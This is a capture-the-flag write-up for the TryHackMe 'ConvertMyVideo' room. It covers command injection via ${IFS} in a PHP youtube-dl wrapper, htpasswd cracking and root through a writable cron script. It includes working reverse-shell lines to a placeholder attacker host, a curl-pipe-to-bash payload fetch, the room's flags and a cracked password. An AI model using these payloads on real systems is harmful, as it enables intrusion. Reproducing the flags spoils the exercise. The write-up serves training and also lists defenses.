---
tags:
  - CTF
  - TryHackMe
  - writeup
  - command-injection
  - youtube-dl
  - php
  - htpasswd
  - hashcat
  - cron
  - linux-privesc
  - apache-md5
difficulty: Medium
platform: TryHackMe
date: 2026-04-26
status: Pwned ✅
flags:
  user: flag{0d8486a0c0c42503bb60ac77f4046ed7}
  root: flag{d9b368018e912b541a4eb68399c5e94a}
---

# ConvertMyVideo — TryHackMe

## Summary

ConvertMyVideo is a youtube-to-MP3 converter web app vulnerable to command injection in the `yt_url` POST parameter, which is concatenated into a `youtube-dl` shell command. The injection is gated behind two filters: an `X-Requested-With: XMLHttpRequest` header check that silently falls through to the index page when missing, and an `explode(" ", $_POST["yt_url"])[0]` that strips everything after the first space. The bypass uses `${IFS}` for whitespace and a leading `--` to terminate youtube-dl's option parsing. Foothold as `www-data` via reverse shell, then privesc through a writable `/var/www/html/tmp/clean.sh` invoked by a root cron job.

---

## Flags

| Flag | Value |
|---|---|
| Secret folder | `admin` |
| Username | `itsmeadmin` |
| User flag | `flag{0d8486a0c0c42503bb60ac77f4046ed7}` |
| Root flag | `flag{d9b368018e912b541a4eb68399c5e94a}` |
| Cracked admin password | `jessie` |

---

## Enumeration

```bash
# /etc/hosts entry
echo "<TARGET_IP> convertmyvideo.thm" | sudo tee -a /etc/hosts

# Full port scan with service detection
nmap -sV -sC -p- --min-rate 5000 <TARGET_IP>
# 22/tcp  open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3
# 80/tcp  open  http    Apache httpd 2.4.29 (Ubuntu)
```

Web app on port 80 presents a single form with a `Video ID` input. Hitting Convert posts to `/`. Directory enumeration:

```bash
gobuster dir -u http://<TARGET_IP>/ \
  -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt \
  -x php,html,txt -t 50
# /index.php  200
# /images     301
# /admin      401   <- HTTP basic auth, our "secret folder"
# /js         301
# /tmp        301
```

Reading `/js/main.js` reveals the AJAX call:

```javascript
$.post("/", { yt_url: "https://www.youtube.com/watch?v=" + $("#ytid").val() }, function (data) {
    data = JSON.parse(data);
    ...
});
```

So the backend takes a `yt_url` POST parameter, expects a JSON response, and the JavaScript prepends the YouTube watch URL before sending.

---

## Step 1 — Diagnosing the silent endpoint

Initial command-injection probes (semicolons, backticks, `$()`, pipes) all returned the same 747-byte index page regardless of payload. Even a clean valid Video ID returned the form HTML, never JSON. This made every payload look broken because there was no oracle to distinguish success from failure.

Several diagnostics ruled out the obvious causes:
- ICMP and TCP egress from the box back to the attacker were tested with five payload variants. None landed.
- tcpdump on tun0 confirmed the channel itself worked (manual ping from box returned).
- Backup file fuzzing (`.bak`, `.swp`, `.old`) found nothing.
- Verbose curl confirmed metacharacters were correctly URL-encoded on the wire.

> [!warning]
> **Silent Failure on Missing Headers Looks Like Broken Injection**
> If every POST returns the same default page including known-good payloads, suspect a header or method gate before suspecting input filtering. The endpoint is technically reachable, just refusing to enter the processing branch.

The fix was reading the source code (after RCE was confirmed). The handler is gated:

```php
if(!empty($_SERVER['HTTP_X_REQUESTED_WITH']) 
   && strtolower($_SERVER['HTTP_X_REQUESTED_WITH']) == 'xmlhttprequest' 
   && $_SERVER['REQUEST_METHOD'] === 'POST')
```

jQuery's `$.post` adds `X-Requested-With: XMLHttpRequest` automatically; raw `curl` does not. Without that header, PHP skips the entire conversion block and falls through to render the form.

---

## Step 2 — Confirming the JSON oracle

Adding the AJAX header instantly produced JSON:

```bash
curl -i -X POST http://<TARGET_IP>/ \
  -H "X-Requested-With: XMLHttpRequest" \
  --data-urlencode "yt_url=test"

# {"status":1,
#  "errors":"ERROR: u'test' is not a valid URL...",
#  "url_orginal":"test",
#  "output":"",
#  "result_url":"/tmp/downloads/69ee8db1c23ac.mp3"}
```

The `errors` field reveals `youtube-dl` is the backend tool. The `output` field is now our oracle for command output.

---

## Step 3 — Command injection bypass

Standard injection failed because of a second filter discovered later in the source:

```php
$yt_url = explode(" ", $_POST["yt_url"])[0];
```

Anything containing a space is truncated at the first space before being passed to the shell. Two pieces are needed to bypass:

1. `--` to tell `youtube-dl` "no more options follow", so the leading semicolon does not get parsed as a flag.
2. `${IFS}` for whitespace. The shell expands this internal field separator variable to a space at execution time, after PHP's explode has already run.

```bash
# RCE confirmed
curl -s -X POST http://<TARGET_IP>/ \
  -H "X-Requested-With: XMLHttpRequest" \
  --data-urlencode "yt_url=--;id;"

# "output":"uid=33(www-data) gid=33(www-data) groups=33(www-data)\n"
```

> [!tip]
> **Use `${IFS}` to Smuggle Spaces Past Whitespace Filters**
> When PHP or other server-side code splits/filters on literal space characters before passing input to a shell, `${IFS}` survives the filter. The shell expands it back to whitespace when the command actually runs, after the filter has done its damage.

---

## Step 4 — Source disclosure and credential discovery

With RCE, dump the source and the htpasswd file:

```bash
# Pull the converter source
curl -s -X POST http://<TARGET_IP>/ \
  -H "X-Requested-With: XMLHttpRequest" \
  --data-urlencode "yt_url=--;cat\${IFS}/var/www/html/index.php;"

# List admin contents
curl -s -X POST http://<TARGET_IP>/ \
  -H "X-Requested-With: XMLHttpRequest" \
  --data-urlencode "yt_url=--;ls\${IFS}/var/www/html/admin;"
# Output: flag.txt, index.php

# Read user flag directly
curl -s -X POST http://<TARGET_IP>/ \
  -H "X-Requested-With: XMLHttpRequest" \
  --data-urlencode "yt_url=--;cat\${IFS}/var/www/html/admin/flag.txt;"
# flag{0d8486a0c0c42503bb60ac77f4046ed7}

# Pull htpasswd
curl -s -X POST http://<TARGET_IP>/ \
  -H "X-Requested-With: XMLHttpRequest" \
  --data-urlencode "yt_url=--;cat\${IFS}/var/www/html/admin/.htpasswd;"
# itsmeadmin:$apr1$tbcm2uwv$UP1ylvgp4.zLKxWj8mc6y/
```

The `admin/index.php` source revealed a second post-auth path: a webshell.

```php
if (isset($_REQUEST['c'])) {
    system($_REQUEST['c']);
    echo "Done :)";
}
```

> [!note]
> **Multiple Foothold Paths Worth Documenting**
> Once admin auth is solved, `/admin/?c=id` runs commands as `www-data` directly via `system()`. This sidesteps the `${IFS}` and `--` gymnastics entirely and is a cleaner foothold if the htpasswd hash cracks fast.

---

## Step 5 — Reverse shell as www-data

Host a payload on Kali:

```bash
mkdir -p ~/ctf/convertmyvideo/www && cd ~/ctf/convertmyvideo/www
cat > sh.sh <<'EOF'
#!/bin/bash
bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1
EOF
python3 -m http.server 8000
```

Listener:

```bash
nc -lvnp 4444
```

Trigger:

```bash
curl -s -X POST http://<TARGET_IP>/ \
  -H "X-Requested-With: XMLHttpRequest" \
  --data-urlencode "yt_url=--;curl\${IFS}<ATTACKER_IP>:8000/sh.sh|bash;"
```

Stabilize once caught:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z to background
stty raw -echo; fg
export TERM=xterm
```

---

## Step 6 — Privilege escalation via writable cron script

Standard cron enumeration came up empty:

```bash
cat /etc/crontab
ls -la /etc/cron.d/ /etc/cron.hourly/ /etc/cron.daily/
# No suspect jobs in any system cron path
```

The script lives in the web tree, not `/etc/cron*`. Find it by searching for writable shell scripts:

```bash
find / -name "*.sh" -writable 2>/dev/null
# /var/www/html/tmp/clean.sh

cat /var/www/html/tmp/clean.sh
# rm -rf downloads
```

Confirmed writable, contents trivial. The script runs as root via a per-user crontab not visible in `/etc/cron*`. Append a reverse shell on a second port to avoid disrupting the first foothold:

```bash
# Second listener on Kali
nc -lvnp 4445

# Inside www-data shell, append (do not overwrite)
echo 'bash -i >& /dev/tcp/<ATTACKER_IP>/4445 0>&1' >> /var/www/html/tmp/clean.sh
chmod +x /var/www/html/tmp/clean.sh
```

> [!important]
> **Append, Don't Overwrite, Cron Targets**
> Using `>>` preserves the script's original behavior so root sees nothing unusual. Overwriting risks breaking expected cleanup behavior, which can trigger investigation, alerts, or full disk if the original was managing space.

Wait under one minute. Root shell pops on 4445.

```bash
root@dmv:~# cat /root/root.txt
flag{d9b368018e912b541a4eb68399c5e94a}
```

---

## Step 7 — Cracking the admin htpasswd hash

For completeness, the htpasswd hash is Apache MD5 (`$apr1$`), hashcat mode 1600:

```bash
echo '$apr1$tbcm2uwv$UP1ylvgp4.zLKxWj8mc6y/' > admin.hash
hashcat -m 1600 -a 0 admin.hash /usr/share/wordlists/rockyou.txt
# itsmeadmin:jessie  (cracked instantly on RTX 4090)
```

---

## Attack Chain Summary

```
Port 80 web app -> form posts yt_url to /
  -> /js/main.js reveals AJAX with X-Requested-With header
  -> POST without header silently returns form HTML (oracle gate)
  -> POST with X-Requested-With: XMLHttpRequest returns JSON oracle
  -> yt_url passed to youtube-dl via shell, but explode(" ") strips after first space
  -> Bypass: --;<cmd>;  with ${IFS} for spaces
  -> RCE as www-data
  -> cat /var/www/html/admin/flag.txt -> USER FLAG
  -> cat /var/www/html/admin/.htpasswd -> itsmeadmin:$apr1$... (hashcat -m 1600 -> jessie)
  -> Reverse shell as www-data on 4444
  -> find / -name *.sh -writable -> /var/www/html/tmp/clean.sh
  -> Append reverse shell line, chmod +x
  -> Root cron triggers script
  -> Reverse shell on 4445 catches root
  -> cat /root/root.txt -> ROOT FLAG
```

---

## Key Concepts

**X-Requested-With Header Gating**

Servers sometimes branch on `$_SERVER['HTTP_X_REQUESTED_WITH'] == 'xmlhttprequest'` to distinguish AJAX requests from direct browser navigation. When testing with raw `curl`, this header is absent, and the request silently falls through to the default page. This is a deliberate but porous form of CSRF mitigation. It costs an attacker one extra header to bypass and is not a security control. The lesson is recognizing the symptom: identical-byte responses across radically different inputs means the request never entered the processing branch at all.

**`${IFS}` Whitespace Bypass**

`IFS` is the bash Internal Field Separator, a variable containing whitespace characters used for word splitting. When PHP, regex filters, or simple sanitizers strip literal space characters (` `) from input before passing to a shell, `${IFS}` survives the filter because it is not a literal space. The shell expands it during command execution, after sanitization has already completed. Common variants include `${IFS}`, `$IFS$1`, `<>`, and brace-expansion tricks. Defense against this requires shell-out-free execution (parameterized exec like `proc_open` with array args, never string concat) or explicit allow-listing of input characters.

**youtube-dl `--` End-of-Options**

POSIX convention treats `--` as a sentinel meaning "no more option flags follow, treat the rest as positional arguments." Without it, command injection through the URL argument can backfire: a leading `;` or `$` may get parsed by the target binary as a malformed flag, producing different errors and breaking the injection. Prepending `--` before the injected value normalizes this and ensures the shell metacharacters reach the actual shell rather than the wrapped binary's argument parser.

**Apache MD5 (`$apr1$`) Hash Format**

The `.htpasswd` file format starts with the username, a colon, and a hashed password. The `$apr1$` prefix indicates Apache's MD5 variant, which is iterated MD5 with a salt (the string between the second and third `$`). Hashcat mode 1600 handles this format. It is computationally cheap on modern GPUs, so weak passwords fall instantly, but the iteration count makes it slower than raw MD5.

**Writable Cron Scripts as Privesc Primitive**

Cron jobs running as root that invoke scripts owned or writable by lower-privileged users are one of the most common Linux privesc patterns. The pattern often hides outside `/etc/cron*` (which only contains system-level crons) and lives in user crontabs at `/var/spool/cron/crontabs/` or in application-specific paths like `/var/www/html/tmp/clean.sh`. The fastest hunt is `find / -writable -name '*.sh' 2>/dev/null` from your low-priv shell, followed by checking each result for evidence of root invocation (modification by root, log entries, parent process tracing with pspy).

---

## Detection / Defense

| Control | What it Prevents |
|---|---|
| Use `proc_open` with array argument list, never string concat | Eliminates shell metacharacter injection at the source |
| Allow-list YouTube video ID format (`[a-zA-Z0-9_-]{11}`) before any concatenation | Drops injection payloads before they reach the shell |
| Run web app as a non-shell user with `nologin` and remove unnecessary binaries from `$PATH` | Reduces post-RCE pivoting capability |
| File integrity monitoring on cron-invoked scripts | Detects appended reverse-shell lines |
| Restrict write permissions in web-accessible directories (`/var/www/html/tmp/` should not contain executables touched by cron) | Prevents the privesc class entirely |
| Enforce CSRF tokens instead of `X-Requested-With` checks | Removes the false sense of security from header gates |

---

## Tools

| Tool | Purpose |
|---|---|
| `nmap` | Port scanning, service version detection |
| `gobuster` | Directory and file enumeration |
| `curl` | Manual HTTP requests, AJAX header injection, payload delivery |
| `tcpdump` | Out-of-band oracle for blind injection testing |
| `python3 -m http.server` | Hosting reverse shell payload |
| `nc` | Reverse shell listener |
| `hashcat` | Apache MD5 (`$apr1$`) cracking, mode 1600 |
| `find` | Locating writable scripts as privesc target |

---

## Lessons Learned

1. **Identical responses across known-good and known-bad inputs means the handler isn't running at all.** Stop testing payloads and start testing the request envelope: headers, method, content-type. The `dQw4w9WgXcQ` baseline returning the same bytes as a malformed payload was the giveaway, but it was missed for several rounds because the focus was on payload variations rather than request shape.

2. **Read JavaScript before assuming the request format.** `main.js` had `$.post()`, which adds the `X-Requested-With` header automatically. Replicating the browser request faithfully would have skipped the diagnostic detour entirely. When a JS framework wraps the request, replicate the wrapper's defaults, not just the visible body.

3. **`${IFS}` belongs in the muscle-memory toolkit for command injection.** When string-based filters strip spaces, `${IFS}` is the first thing to try. It costs nothing to test and routinely defeats naive sanitization. Same goes for `<`, `>`, and brace expansion tricks.

4. **When system cron paths come up empty, search the web tree.** Application-specific cleanup scripts in `/var/www/html/tmp/` or similar are common privesc targets and never appear in `/etc/cron*`. `find / -writable -name '*.sh' 2>/dev/null` is faster than enumerating every cron directory.

5. **Always run a second listener before triggering privesc.** Appending to `clean.sh` with the same port as the foothold shell would have killed both shells if the cron fired during the edit. Different port, different terminal, no overlap.

---

## Tools Used

| Tool | Purpose |
|---|---|
| `nmap` | Port scanning / service enumeration |
| `gobuster` | Directory busting |
| `curl` | Crafted POST requests with custom headers |
| `tcpdump` | Blind injection oracle (ICMP/TCP) |
| `python3 -m http.server` | Payload hosting |
| `nc` | Reverse shell listeners |
| `hashcat` | Hash cracking (`-m 1600`) |
| `find` | Writable script discovery |

---

*TryHackMe — ConvertMyVideo | Pwned*
